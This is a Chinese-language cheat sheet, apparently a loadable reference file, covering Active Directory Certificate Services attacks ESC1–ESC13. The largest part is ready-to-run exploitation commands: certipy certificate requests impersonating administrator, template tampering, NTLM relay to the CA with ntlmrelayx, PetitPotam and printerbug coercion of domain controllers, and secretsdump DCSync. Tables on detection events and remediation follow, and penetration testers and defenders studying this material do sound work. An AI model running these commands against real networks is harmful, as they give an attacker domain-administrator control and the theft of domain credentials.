# AD CS ESC1–ESC13 速查矩阵

> **加载判据**：当你需要完整的 ESC 漏洞矩阵（含条件、影响、利用命令与检测要点）时加载。
## 1. ESC 漏洞矩阵

| ESC | 名称 | 条件 | 影响 | 难度 |
|---|---|---|---|---|
| **ESC1** | 申请人自填 SAN | 模板：CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT + Client Auth EKU + 低权限可注册 | **域管理员** | 简单 |
| **ESC2** | Any Purpose EKU | 模板：Any Purpose (2.5.29.37.0) 或无 EKU + 低权限可注册 | **域管理员** | 简单 |
| **ESC3** | 注册代理 | 注册代理模板 + 另一个允许按需代签（on-behalf-of）的模板 | **域管理员** | 中等 |
| **ESC4** | 模板 ACL | 对 AD 中模板对象有写入权限 | **域管理员** | 中等 |
| **ESC5** | CA 对象 ACL | 对 CA 对象或 PKI 相关容器有写入权限 | **CA 失陷** | 中等 |
| **ESC6** | EDITF_ATTRIBUTESUBJECTALTNAME2 | CA 标志允许任意请求携带 SAN | **域管理员** | 简单 |
| **ESC7** | CA 官员权限滥用 | 对 CA 拥有 ManageCA 或 ManageCertificates | **域管理员** | 中等 |
| **ESC8** | 对 HTTP 的 NTLM 中继 | HTTP 注册端点未启用 HTTPS/EPA | **域管理员** | 中等 |
| **ESC9** | 无安全扩展 | StrongCertificateBindingEnforcement ≠ 2、CT_FLAG_NO_SECURITY_EXTENSION | **身份冒用** | 困难 |
| **ESC10** | 弱证书映射 | CertificateMappingMethods 含 UPN/隐式映射 | **身份冒用** | 困难 |
| **ESC11** | 对 RPC 的 NTLM 中继 | CA RPC 注册未强制加密 | **域管理员** | 中等 |
| **ESC12** | YubiHSM 上的 CA | 可 Shell 访问 CA 且能访问 YubiHSM 密钥 | **黄金证书** | 困难 |
| **ESC13** | OID 组关联 | 颁发策略 OID 关联到 AD 组 + 可注册模板 | **组成员身份** | 中等 |
## 2. 单行利用命令

### ESC1

```bash
# 枚举
certipy find -u user@domain.com -p pass -dc-ip DC -vulnerable -stdout | grep -A 20 "ESC1"

# 利用
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template VulnTemplate -upn administrator@domain.com

# 认证
certipy auth -pfx administrator.pfx -dc-ip DC
```

### ESC2

```bash
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template AnyPurpose -upn administrator@domain.com
certipy auth -pfx administrator.pfx -dc-ip DC
```

### ESC3

```bash
# 步骤 1：取得注册代理证书
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template EnrollmentAgentTemplate

# 步骤 2：以管理员名义申请
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template User -on-behalf-of 'DOMAIN\administrator' -pfx enrollmentagent.pfx

certipy auth -pfx administrator.pfx -dc-ip DC
```

### ESC4

```bash
# 修改模板 → 转为 ESC1
certipy template -u user@domain.com -p pass -template VulnTemplate -save-old -dc-ip DC

# 按 ESC1 利用
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template VulnTemplate -upn administrator@domain.com

# 清理
certipy template -u user@domain.com -p pass -template VulnTemplate \
  -configuration VulnTemplate.json -dc-ip DC
```

### ESC6

```bash
# 确认标志
certutil -config "ca.domain.com\CORP-CA" -getreg policy\EditFlags
# 查找 EDITF_ATTRIBUTESUBJECTALTNAME2

certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template User -upn administrator@domain.com
certipy auth -pfx administrator.pfx -dc-ip DC
```

### ESC7

```bash
# 启用 SubCA 模板（ManageCA）
certipy ca -u user@domain.com -p pass -ca CORP-CA -dc-ip DC -enable-template SubCA

# 申请（会被拒绝并进入待审批）
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template SubCA -upn administrator@domain.com
# 记录请求 ID

# 批准（ManageCertificates）
certipy ca -u user@domain.com -p pass -ca CORP-CA -dc-ip DC -issue-request ID

# 取回
certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com -retrieve ID
certipy auth -pfx administrator.pfx -dc-ip DC
```

### ESC8

```bash
# 配置中继
ntlmrelayx.py -t http://ca.domain.com/certsrv/certfnsh.asp -smb2support \
  --adcs --template DomainController

# 强制 DC 认证
PetitPotam.py RELAY_HOST DC01.domain.com
# 或：printerbug.py DOMAIN/user:pass@DC01 RELAY_HOST

# 用捕获的证书认证
certipy auth -pfx dc01.pfx -dc-ip DC
# 用 DC 机器账户执行 DCSync
secretsdump.py -hashes :DC01_HASH DOMAIN/DC01\$@DC -just-dc
```

### ESC11

```bash
ntlmrelayx.py -t "rpc://ca.domain.com" -rpc-mode ICPR -icpr-ca-name "CORP-CA" \
  -smb2support --adcs --template DomainController

# 强制认证与捕获方式同 ESC8
```

### ESC13

```bash
# 枚举 OID 组关联
certipy find -u user@domain.com -p pass -dc-ip DC -vulnerable -stdout | grep -A 10 "ESC13"

certipy req -u user@domain.com -p pass -ca CORP-CA -target ca.domain.com \
  -template ESC13Template
certipy auth -pfx user.pfx -dc-ip DC
# 验证组成员身份是否已被添加
```## 3. 检测特征

| ESC | 检测方法 |
|---|---|
| ESC1/2 | 事件 4887：证书请求中的 SAN 与申请者不一致 |
| ESC3 | 事件 4887：注册代理请求 + 后续的 on-behalf-of 请求 |
| ESC4 | 事件 5136：目录服务对象（模板）被修改 |
| ESC6 | 审计 CA 上的 `EDITF_ATTRIBUTESUBJECTALTNAME2` 标志 |
| ESC7 | 事件 4870/4882：CA 配置变更 |
| ESC8 | 网络层：对 HTTP 注册端点的 NTLM 认证 |
| ESC9/10 | 事件 4768：证书映射不匹配的 PKINIT 认证 |
| ESC11 | 网络层：对 CA RPC 接口的 NTLM 认证 |
| ESC13 | 事件 4887：注册带有 OID 组关联的模板 |
## 4. 工具对比

| 功能 | Certipy（Python） | Certify（C#） | ForgeCert（C#） |
|---|---|---|---|
| **平台** | Linux/Windows | Windows | Windows |
| **枚举** | 支持（`find`） | 支持（`find`） | 否 |
| **ESC1-4** | 支持 | 支持 | 否 |
| **ESC5-8** | 支持 | 部分支持 | 否 |
| **ESC9-13** | 支持（最新版） | 否 | 否 |
| **修改模板** | 支持 | 否 | 否 |
| **CA 备份** | 支持 | 否 | 否 |
| **伪造证书** | 支持（`forge`） | 否 | 支持 |
| **认证（PKINIT）** | 支持（`auth`） | 否 | 否 |
| **中继集成** | 通过 ntlmrelayx | 不适用 | 不适用 |
## 5. 修复速查

| ESC | 修复方式 |
|---|---|
| ESC1 | 移除 `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`，或限制可注册对象 |
| ESC2 | 移除 "Any Purpose" EKU，改为具体 EKU |
| ESC3 | 把注册代理模板限制为特定用户 |
| ESC4 | 审计并收紧证书模板上的写入 ACL |
| ESC6 | 移除 `EDITF_ATTRIBUTESUBJECTALTNAME2` 标志：`certutil -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2` |
| ESC7 | 将 ManageCA/ManageCertificates 限制为必要管理员 |
| ESC8 | 注册端点强制 HTTPS + EPA；停用 HTTP |
| ESC9/10 | 在所有 DC 上设置 `StrongCertificateBindingEnforcement = 2` |
| ESC11 | 在 CA RPC 接口上设置 `IF_ENFORCEENCRYPTICERTREQUEST` |
| ESC13 | 审计颁发策略中的 OID 组关联 |
